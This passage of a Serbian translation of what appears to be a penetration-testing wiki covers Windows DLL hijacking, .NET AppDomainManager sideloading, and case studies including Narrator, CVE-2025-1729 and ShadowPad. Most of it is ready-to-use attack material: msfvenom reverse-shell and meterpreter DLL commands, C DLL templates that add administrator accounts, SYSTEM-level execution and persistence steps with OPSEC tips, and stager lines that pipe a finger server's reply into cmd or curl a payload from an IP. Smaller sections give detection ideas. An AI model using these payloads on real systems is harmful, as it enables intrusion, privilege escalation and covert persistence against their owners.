- Pokrenite potpisanu binarnu datoteku za koju se zna da pomoću navedene tehnike traži xmllite.dll po imenu. Loader pronalazi import preko zadate putanje DllPath i učitava vaš DLL.

Primećeno je da se ova tehnika koristi u stvarnim napadima za višefazne lance sideloadinga: početni pokretač postavlja pomoćni DLL, koji zatim pokreće binarnu datoteku sa Microsoftovim potpisom, podložnu hijackingu, uz prilagođeni DllPath kako bi se iz pripremnog direktorijuma prinudno učitao napadačev DLL.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET AppDomainManager hijacking preko `.exe.config`

Kod meta zasnovanih na **.NET Frameworku**, sideloading se može izvesti **pre `Main()`** bez menjanja memorije, zloupotrebom datoteke **`.exe.config`** koja se nalazi uz aplikaciju. Umesto da se oslanja samo na redosled pretrage Win32 DLL-ova, napadač postavlja legitimnu .NET EXE datoteku pored zlonamerne konfiguracione datoteke i jednog ili više sklopova pod svojom kontrolom.

Kako lanac funkcioniše:<sup>[[15]](#references)[[22]](#references)</sup>
1. Pokreće se host EXE, a **CLR čita `<exe>.config`**.
2. Konfiguracija postavlja **`<appDomainManagerAssembly>`** i **`<appDomainManagerType>`** tako da runtime instancira `AppDomainManager` pod kontrolom napadača.
3. Zlonamerni menadžer dobija mogućnost **izvršavanja pre `Main()`** unutar pouzdanog host procesa.
4. Ista konfiguracija može naterati CLR da prvo pronađe lokalne sklopove (na primer `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) i može oslabiti validaciju i telemetriju runtime okruženja bez direktnog menjanja koda u memoriji.

Obrazac karakterističan za kampanje (tačna struktura ugnježđivanja može se razlikovati u zavisnosti od direktive / verzije CLR-a):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Zašto je ovo korisno:
- **`<probing privatePath="."/>`** zadržava razrešavanje assembly-ja u direktorijumu aplikacije, čime taj direktorijum postaje predvidljivo mesto za sideloading.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** preusmeravaju izvršavanje na kod napadača tokom inicijalizacije CLR-a, pre nego što se pokrene logika legitimne aplikacije.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** može da omogući aplikaciji s punim privilegijama da učita nepotpisane ili izmenjene assembly-je bez neuspešne provere strong-name potpisa.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** sprečava preusmeravanja na novije assembly-je na osnovu politike izdavača.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** čini izbor runtime okruženja predvidljivijim.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** je posebno zanimljiv jer **CLR isključuje sopstvenu vidljivost kroz ETW** putem konfiguracije, umesto da implant menja `EtwEventWrite` u memoriji.

Obrazac delovanja primećen u nedavnim kampanjama:
- Faza 1 postavlja `setup.exe`, `setup.exe.config` i lokalne assembly-je.
- Faza 2 ih kopira u uverljiv direktorijum za **AppData ažuriranja**, preimenuje host u nešto poput `update.exe` i ponovo ga pokreće putem **zakazanog zadatka**.
- Faza 3 proverava kontekst izvršavanja (na primer, očekivani roditeljski proces `svchost.exe` iz Task Scheduler-a) pre učitavanja konačnog RAT DLL-a ili njegovog export-a.

Ideje za otkrivanje:
- Potpisane ili na drugi način legitimne **.NET izvršne datoteke** koje se pokreću uz sumnjive **`.config`** datoteke u istom direktorijumu, na lokacijama u koje korisnik može da upisuje.
- Datoteke `.config` koje sadrže **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** ili **`etwEnable enabled="false"`**.
- Zakazani zadaci koji ponovo pokreću preimenovane izvršne datoteke za ažuriranje iz **`%LOCALAPPDATA%`** ili direktorijuma `\bin\update\` specifičnih za aplikaciju.
- Lanci roditeljskih i potomskih procesa u kojima zakazani zadatak pokreće pouzdan .NET host, koji odmah zatim učitava assembly-je drugih proizvođača iz sopstvenog direktorijuma.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Izuzeci od redosleda pretrage DLL-ova prema dokumentaciji za Windows

U dokumentaciji za Windows navedeni su određeni izuzeci od standardnog redosleda pretrage DLL-ova:

- Kada sistem naiđe na **DLL koji ima isto ime kao DLL već učitan u memoriju**, preskače uobičajenu pretragu. Umesto toga, proverava preusmeravanje i manifest pre nego što upotrebi DLL koji je već u memoriji. **U ovom slučaju sistem ne pretražuje lokacije za DLL**.
- Kada je DLL prepoznat kao **poznati DLL** za trenutnu verziju Windows-a, sistem koristi svoju verziju tog poznatog DLL-a, zajedno sa svim DLL-ovima od kojih on zavisi, **bez sprovođenja pretrage**. Ključ registra **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** sadrži listu tih poznatih DLL-ova.
- Ako **DLL ima zavisnosti**, pretraga DLL-ova od kojih zavisi obavlja se kao da su navedeni samo po **imenima modula**, bez obzira na to da li je početni DLL identifikovan punom putanjom.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Povećanje privilegija

**Uslovi**:

- Identifikujte proces koji radi ili će raditi sa **drugačijim privilegijama** (horizontalno ili lateralno kretanje) i kojem **nedostaje DLL**.
- Uverite se da je **pristup za pisanje** dostupan za svaki **direktorijum** u kojem će se **DLL** **tražiti**. Ta lokacija može biti direktorijum izvršne datoteke ili direktorijum u okviru sistemske putanje.

Ovi preduslovi su podrazumevano retki: izvršnim datotekama s povišenim privilegijama obično ne nedostaju DLL zavisnosti, a standardni korisnici uglavnom ne mogu da upisuju u direktorijume na sistemskoj putanji pretrage. Ipak, pogrešno konfigurisana okruženja mogu da ispune oba uslova.\
Ako su uslovi ispunjeni, pogledajte projekat [UACME](https://github.com/hfiref0x/UACME). Iako mu je glavni cilj zaobilaženje UAC-a, sadrži PoC primere za DLL hijacking za određene verzije Windows-a, koji se često mogu prilagoditi direktorijumu u koji možete da upisujete.

Imajte u vidu da možete **proveriti svoja prava pristupa direktorijumu** ovako:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

I **proverite dozvole svih fascikli unutar PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Takođe možete proveriti uvoze izvršne datoteke i izvoze dll datoteke pomoću:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Za kompletan vodič o tome kako **zloupotrebiti DLL Hijacking za eskalaciju privilegija** kada imate dozvolu za pisanje u **direktorijum u sistemskoj putanji**, pogledajte:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Automatizovani alati

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)proveriće da li imate dozvolu za pisanje u bilo kom direktorijumu unutar sistemske putanje PATH.\
Drugi zanimljivi automatizovani alati za otkrivanje ove ranjivosti su **PowerSploit funkcije**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ i _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Primer

Ako pronađete scenario koji se može iskoristiti, jedan od najvažnijih uslova za uspešnu eksploataciju jeste da **napravite DLL koji izvozi bar sve funkcije koje će izvršni fajl uvesti iz njega**. Imajte na umu da je DLL Hijacking koristan za [eskalaciju sa nivoa Medium Integrity na High **(zaobilaženjem UAC-a)**](../../authentication-credentials-uac-and-efs/index.html#uac) ili sa[ **High Integrity na SYSTEM**](../index.html#from-high-integrity-to-system)**.** Primer **kako napraviti ispravan DLL** možete pronaći u ovoj analizi DLL hijacking-a usmerenoj na njegovo korišćenje za izvršavanje: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Pored toga, u **narednom odeljk**u možete pronaći nekoliko **osnovnih primera DLL koda** koji mogu poslužiti kao **šabloni** ili za pravljenje **DLL-a koji izvozi funkcije koje nisu potrebne**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Pravljenje i kompajliranje DLL-ova**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proksiranje DLL-ova**

U suštini, **DLL proksi** je DLL koji može da **izvrši vaš zlonamerni kod kada se učita**, ali i da **izlaže funkcije** i **radi** kako se **očekuje**, tako što **prosleđuje sve pozive pravoj biblioteci**.

Pomoću alata [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) ili [**Spartacus**](https://github.com/Accenture/Spartacus) možete **navesti izvršni fajl i izabrati biblioteku** koju želite da proksirate, pa **generisati proksirani DLL**, ili **navesti DLL** i **generisati proksirani DLL**.

### **Meterpreter**

**Dobijte reverznu ljusku (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Nabavite meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Kreirajte korisnika (x86, nisam video verziju za x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Vaša sopstvena

U mnogim slučajevima, DLL koji kompajlirate mora **da izvozi svaku funkciju koju proces žrtve uvozi**. Ako nedostaje obavezni izvoz, binarna datoteka ne može da ga razreši i eksploatacija ne uspeva.

<details>
<summary>C šablon za DLL (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Primer C++ DLL-a sa kreiranjem korisnika</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternativni C DLL sa ulaznom tačkom niti</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT DLL sa inicijalizacijom pokrenutom pozivom izvezene funkcije

Samostalna **.NET NativeAOT deljena biblioteka** može se koristiti kao podmetnuti nativni DLL bez implementiranja eksplicitne funkcije `DllMain`. Izvezite statičke C# metode pomoću `[UnmanagedCallersOnly(EntryPoint = "...")]`; kada nativni host pozove jednu od tih ulaznih tačaka koje je generisao kompajler, NativeAOT inicijalizuje modul, a metoda `[ModuleInitializer]` izvršava se pre tela izvezene C# metode. Za rad dobijene datoteke nije potrebno da .NET runtime bude zasebno instaliran.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL i dalje mora da sadrži **nazive izvezenih funkcija i potpise kompatibilne sa ABI-jem** koje izabrani host zaista poziva. Minimalne implementacije mogu biti dovoljne da pokrenu inicijalizaciju, ali nedostajuće izvezene funkcije mogu sprečiti učitavanje, a pogrešan potpis može narušiti ispravnost poziva. Popišite funkcije koje host uvozi i proverite rezultat pomoću `dumpbin /exports payload.dll` pre nego što izlaznoj datoteci date naziv zavisnosti koji host očekuje.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimalni NativeAOT DLL sa izvezenim funkcijama</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Konfigurišite projekat kao samostalnu nativnu Windows deljenu biblioteku:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Postavite preimenovani DLL pored kopiranog, ranjivog izvršnog fajla i pokrenite host putem putanje izvršavanja koja poziva kompatibilni export. Ovaj pristup sa inicijalizatorom izbegava obavljanje složenih operacija direktno u `DllMain`, ali preduslovi za sideload ostaju nepromenjeni: loader mora da razreši zavisnost po imenu, izabere direktorijum aplikacije i ne sme prethodno da je razreši putem KnownDLLs, već učitanog modula, SxS preusmeravanja ili restriktivnih `LOAD_LIBRARY_SEARCH_*` zastavica.<sup>[[26]](#references)[[30]](#references)</sup>

Za uobičajene izvorne šablone pogledajte [Windows C payload-e](../windows-c-payloads.md). Prva faza učitana putem sideload-a može zatim da izvede [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ali to je zasebna tehnika ubrizgavanja, a ne deo razrešavanja DLL-a.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Detekcija: učitavanje biblioteka uz maskiranje DLL-ova

Elastic Defend 9.5.0 dopunjuje događaj učitavanja biblioteke poljem `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` kada učitani fajl nije potpisan Microsoft potpisom, a njegovo ime se poklapa sa imenom iz Elastic-ovog keširanog inventara Windows/sistemskih DLL-ova. Time se analiza inventara imena fajlova, sistemske lokacije i potpisa premešta u senzor na krajnjem uređaju; osnovni EQL se zato može svesti na:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Tretirajte obogaćivanje podataka kao važan trag za dalju istragu, a ne kao dokaz samo po sebi. Pouzdanost procene raste kada potpisani host proces učitava DLL iz sopstvenog direktorijuma **u koji korisnik može da upisuje**, kada DLL nema potpis ili mu se ne veruje i kada `dll.Ext.relative_file_creation_time` pokazuje da je napravljen neposredno pre učitavanja. Ograničite izuzetke na tačnu kombinaciju izdavača, host procesa i instalacione putanje; nemojte globalno isključivati detekciju za naziv DLL-a koji se poklapa s drugim nazivom, jer legitimni instalacioni programi i aplikacije mogu da isporučuju sopstvene biblioteke čiji nazivi liče na sistemske.<sup>[[26]](#references)</sup>

Na senzorima bez tog obogaćivanja, približno otkrijte isto ponašanje povezivanjem naziva DLL-a koji se poklapa s drugim nazivom, putanje učitavanja van sistemskih direktorijuma, nepostojećeg ili nepouzdanog Microsoft potpisa i kratkog intervala između kreiranja datoteke i učitavanja. Za to su potrebni ažuran inventar naziva DLL-ova i usko definisani izuzeci za `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` i druge odobrene putanje za instalaciju.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Studija slučaja: preuzimanje OneCore TTS lokalizacionog DLL-a koji koristi Narrator (pristupačnost/ATs)

Windows Narrator.exe pri pokretanju i dalje traži predvidljiv lokalizacioni DLL specifičan za jezik, što se može zloupotrebiti za proizvoljno izvršavanje koda i održavanje pristupa.<sup>[[7]](#references)</sup>

Ključne činjenice
- Putanja koju program proverava (aktuelne verzije): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Ranija putanja (starije verzije): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Ako se na OneCore putanji nalazi DLL koji napadač kontroliše i u koji može da upisuje, DLL se učitava i `DllMain(DLL_PROCESS_ATTACH)` se izvršava. Nisu potrebni exporti.

Otkrivanje pomoću Procmon-a
- Filter: `Process Name is Narrator.exe` i `Operation is Load Image` ili `CreateFile`.
- Pokrenite Narrator i posmatrajte pokušaj učitavanja sa navedene putanje.

Minimalni DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC tišina
- Naivan hijack će proizvesti zvuk ili istaći elemente korisničkog interfejsa. Da biste ostali neprimetni, pri učitavanju nabrojte Narrator niti, otvorite glavnu nit (`OpenThread(THREAD_SUSPEND_RESUME)`) i primenite `SuspendThread` na nju; nastavite rad u sopstvenoj niti. Kompletan kod pogledajte u PoC-u.<sup>[[8]](#references)</sup>

Pokretanje i trajnost putem konfiguracije pristupačnosti
- Korisnički kontekst (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Uz navedenu konfiguraciju, pokretanje Narrator-a učitava podmetnuti DLL. Na bezbednoj radnoj površini (ekranu za prijavljivanje), pritisnite CTRL+WIN+ENTER da pokrenete Narrator; vaš DLL se izvršava kao SYSTEM na bezbednoj radnoj površini.

Izvršavanje kao SYSTEM pokrenuto putem RDP-a (bočno kretanje)
- Dozvolite klasični RDP bezbednosni sloj: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Povežite se sa hostom putem RDP-a i na ekranu za prijavljivanje pritisnite CTRL+WIN+ENTER da pokrenete Narrator; vaš DLL se izvršava kao SYSTEM na bezbednoj radnoj površini.
- Izvršavanje se zaustavlja kada se RDP sesija zatvori — odmah obavite injektovanje ili migraciju.

Donesite sopstveni alat za pristupačnost (BYOA)
- Možete klonirati unos u registru za ugrađeni alat za pristupačnost (AT), npr. CursorIndicator, izmeniti ga tako da pokazuje na proizvoljnu binarnu datoteku ili DLL, uvesti ga, a zatim podesiti `configuration` na ime tog AT-a. Time se proizvoljno izvršavanje obavlja posredstvom okvira za pristupačnost.

Napomene
- Upisivanje u `%windir%\System32` i menjanje HKLM vrednosti zahtevaju administratorska prava.
- Celokupna logika payload-a može se nalaziti u `DLL_PROCESS_ATTACH`; eksportovane funkcije nisu potrebne.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Studija slučaja: CVE-2025-1729 - Eskalacija privilegija pomoću TPQMAssistant.exe

Ovaj slučaj prikazuje **Phantom DLL Hijacking** u Lenovo TrackPoint Quick Menu (`TPQMAssistant.exe`), evidentiran kao **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Detalji ranjivosti

- **Komponenta**: `TPQMAssistant.exe` nalazi se na lokaciji `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Zakazani zadatak**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` pokreće se svakog dana u 9:30 u kontekstu prijavljenog korisnika.
- **Dozvole direktorijuma**: Korisnici iz grupe `CREATOR OWNER` mogu da upisuju u direktorijum, što lokalnim korisnicima omogućava da u njega smeste proizvoljne datoteke.
- **Ponašanje pri pretraživanju DLL-ova**: Prvo pokušava da učita `hostfxr.dll` iz svog radnog direktorijuma i beleži „NAME NOT FOUND“ ako datoteka nedostaje, što ukazuje na to da pretraga lokalnog direktorijuma ima prednost.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementacija eksploatacije

Napadač može da smesti zlonamerni `hostfxr.dll` stub u isti direktorijum i iskoristi DLL koji nedostaje da bi postigao izvršavanje koda u kontekstu korisnika:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Tok napada

1. Kao standardni korisnik, smestite `hostfxr.dll` u `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Sačekajte da se zakazani zadatak pokrene u 9:30 u kontekstu trenutnog korisnika.
3. Ako je administrator prijavljen kada se zadatak izvrši, zlonamerni DLL se pokreće u administratorskoj sesiji sa srednjim nivoom integriteta.
4. Povežite standardne tehnike zaobilaženja UAC-a da biste prešli sa srednjeg nivoa integriteta na SYSTEM privilegije.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Studija slučaja: MSI dropper sa CustomAction + DLL side-loading preko potpisanog host procesa (wsc_proxy.exe)

Akteri pretnji često kombinuju dropper-e zasnovane na MSI-ju sa DLL side-loading tehnikom kako bi izvršili payload-e u okviru pouzdanog, potpisanog procesa.<sup>[[10]](#references)</sup>

Pregled lanca
- Korisnik preuzima MSI. CustomAction se neprimetno pokreće tokom instalacije preko GUI-ja (npr. LaunchApplication ili VBScript akcija) i rekonstruiše sledeću fazu iz ugrađenih resursa.
- Dropper upisuje legitimnu, potpisanu EXE datoteku i zlonamerni DLL u isti direktorijum (primer para: wsc_proxy.exe koji je potpisao Avast + wsc.dll pod kontrolom napadača).
- Kada se potpisana EXE datoteka pokrene, Windows redosled pretrage DLL-ova najpre učitava wsc.dll iz radnog direktorijuma, čime se izvršava napadačev kod u okviru potpisanog procesa (ATT&CK T1574.001).

Analiza MSI-ja (šta tražiti)
- Tabela CustomAction:
  - Potražite unose koji pokreću izvršne datoteke ili VBScript. Primer sumnjivog obrasca: LaunchApplication u pozadini izvršava ugrađenu datoteku.
  - U programu Orca (Microsoft Orca.exe) pregledajte tabele CustomAction, InstallExecuteSequence i Binary.
- Ugrađeni/podeljeni payload-i u MSI CAB-u:
  - Administrativno izdvajanje: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Ili koristite lessmsi: lessmsi x package.msi C:\out
  - Potražite više malih fragmenata koje VBScript CustomAction spaja i dešifruje. Uobičajen tok:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktični sideloading pomoću wsc_proxy.exe
- Smestite ove dve datoteke u istu fasciklu:
  - wsc_proxy.exe: legitimni potpisani host (Avast). Proces pokušava da učita wsc.dll po imenu iz svog direktorijuma.
  - wsc.dll: napadačev DLL. Ako nisu potrebni određeni eksporti, DllMain može biti dovoljan; u suprotnom, napravite proxy DLL i prosledite potrebne eksporte originalnoj biblioteci, dok se payload izvršava u DllMain.
- Napravite minimalni DLL payload:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Za zahteve u vezi sa eksportima, koristite okvir za prosleđivanje poziva (npr. DLLirant/Spartacus) da generišete DLL koji prosleđuje pozive i istovremeno izvršava vaš payload.

- Ova tehnika se oslanja na razrešavanje imena DLL-a u programu domaćinu. Ako domaćin koristi apsolutne putanje ili bezbedne opcije učitavanja (npr. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), preotimanje može da ne uspe.
- KnownDLLs, SxS i prosleđeni eksporti mogu da utiču na redosled pretrage i moraju se uzeti u obzir pri izboru programa domaćina i skupa eksporta.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Potpisane trijade + šifrovani payloadi (studija slučaja ShadowPad)

Check Point je opisao kako Ink Dragon postavlja ShadowPad pomoću **trijade od tri datoteke** da bi se uklopio u legitiman softver, dok glavni payload ostaje šifrovan na disku:<sup>[[12]](#references)</sup>

1. **Potpisani EXE domaćina** – zloupotrebljavaju se programi proizvođača kao što su AMD, Realtek ili NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Napadači preimenuju izvršnu datoteku tako da izgleda kao Windows binarna datoteka (na primer `conhost.exe`), ali Authenticode potpis ostaje važeći.
2. **Zlonamerni DLL učitavač** – smešta se pored EXE datoteke pod očekivanim imenom (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL je obično MFC binarna datoteka obfuskirana okvirom ScatterBrain; njegov jedini zadatak je da pronađe šifrovani blob, dešifruje ga i reflektivno mapira ShadowPad.
3. **Šifrovani blob sa payloadom** – često se čuva kao `<name>.tmp` u istom direktorijumu. Nakon što dešifrovani payload mapira u memoriju, učitavač briše TMP datoteku kako bi uništio forenzičke dokaze.

Napomene o načinu rada:

* Preimenovanje potpisanog EXE-a (uz zadržavanje originalnog `OriginalFileName` u PE zaglavlju) omogućava mu da se predstavlja kao Windows binarna datoteka, a da pritom zadrži potpis proizvođača; zato oponašajte naviku Ink Dragon-a da postavlja binarne datoteke koje izgledaju kao `conhost.exe`, a zapravo su AMD/NVIDIA uslužni programi.
* Pošto izvršna datoteka ostaje pouzdana, za zaobilaženje većine kontrola koje dozvoljavaju samo odobrene programe dovoljno je da vaš zlonamerni DLL stoji pored nje. Usredsredite se na prilagođavanje DLL učitavača; potpisani matični program obično može da se pokreće bez izmena.
* ShadowPad-ov dešifrator očekuje da TMP blob bude pored učitavača i da bude moguće pisati u njega kako bi mogao da isprazni datoteku nakon mapiranja. Ostavite mogućnost pisanja u direktorijum dok se payload ne učita; kada se nađe u memoriji, TMP datoteka može bezbedno da se obriše radi OPSEC-a.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS stager + lanac učitavanja iz arhive u fazama (finger → tar/curl → WMI)

Operateri kombinuju DLL sideloading sa LOLBAS-om tako da je jedini prilagođeni artefakt na disku zlonamerni DLL pored pouzdanog EXE-a:<sup>[[1]](#references)</sup>

- **Učitavač udaljenih komandi (Finger):** Skriveni PowerShell pokreće `cmd.exe /c`, preuzima komande sa Finger servera i prosleđuje ih kroz cevovod u `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` preuzima tekst preko TCP/79; `| cmd` izvršava odgovor servera, omogućavajući operaterima da menjaju drugu fazu na strani servera.

- **Ugrađeno preuzimanje/raspakivanje:** Preuzmite arhivu sa bezazlenom ekstenzijom, raspakujte je i pripremite ciljni program za sideloading zajedno sa DLL-om u nasumičnoj fascikli `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` skriva prikaz napretka i prati preusmerenja; `tar -xf` koristi tar ugrađen u Windows.

